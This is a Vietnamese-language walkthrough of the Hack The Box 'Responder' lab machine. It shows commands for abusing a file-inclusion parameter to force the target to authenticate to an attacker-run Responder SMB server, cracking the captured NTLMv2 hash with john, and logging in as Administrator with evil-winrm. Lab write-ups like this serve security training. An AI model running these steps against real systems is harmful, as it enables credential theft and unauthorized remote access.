<div style="font-size: 18px; line-height: 1.6;">

# Responder-HTB

<p align="center">
  <img src="image.png" alt="Responder-HTB cover" width="70%" />
</p>

## 1. Dò quét và thu thập thông tin

Quét với `nmap`:

<p align="center">
  <img src="image-1.png" alt="Nmap scan" width="60%" />
</p>

Thấy có port `80` (http) và port `5985` (WinRM) đang mở.

Thử truy cập vào trang web bằng IP thì nó tự chuyển hướng sang domain `unika.htb`. Ta thêm dòng `<ip> unika.htb` vào file `/etc/hosts` để truy cập được trang web:

<p align="center">
  <img src="image-2.png" alt="Edit hosts and open website" width="60%" />
</p>

---

## 2. Khai thác LFI / RFI và bắt NTLMv2 Hash bằng Responder

Quan sát trên trang web thấy có phần đổi ngôn ngữ, khi bấm vào URL sẽ có dạng:

```text
[http://unika.htb/index.php?page=french.html](http://unika.htb/index.php?page=french.html)
```

Khả năng cao chỗ tham số `page=` này bị lỗi **LFI / RFI (Local/Remote File Inclusion)**.

Do máy mục tiêu chạy Windows nên ta có thể lợi dụng **Responder** để dựng 1 server SMB giả, ép máy mục tiêu kết nối ngược về máy mình nhằm bắt **NTLMv2 hash** của user.

* **Đầu tiên:** chạy `responder` ở máy attack (nhớ thay `tun0` bằng card mạng VPN của bạn nếu khác):
  ```bash
  sudo responder -I tun0
  ```
* **Sau đó:** truyền đường dẫn trỏ về máy attack trên thanh URL của trang web:
  ```text
  [http://unika.htb/index.php?page=//](http://unika.htb/index.php?page=//)<attack ip>/somefile
  ```

<p align="center">
  <img src="image-3.png" alt="Responder capture NTLMv2 hash" width="60%" />
</p>

---

## 3. Bẻ khóa mật khẩu và lấy Flag

Bum ba la bum, ta đã bắt được NTLMv2 hash của user `Administrator`. Lưu đoạn hash đó vào file `hash.txt` rồi dùng `john` để bẻ khóa:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

<p align="center">
  <img src="image-4.png" alt="Crack hash with john" width="60%" />
</p>

Sau khi có được password là `badminton`, do lúc đầu quét `nmap` thấy có mở port `5985` (WinRM) nên ta dùng `evil-winrm` để đăng nhập thẳng vào máy mục tiêu:

```bash
evil-winrm -i <target ip> -u Administrator -p badminton
```

<p align="center">
  <img src="image-5.png" alt="evil-winrm login" width="60%" />
</p>

Vào thư mục Desktop của user `mike` để lấy flag và bum ba la bum.

<p align="center">
  <img src="image-6.png" alt="evil-winrm login" width="60%" />
</p>

</div>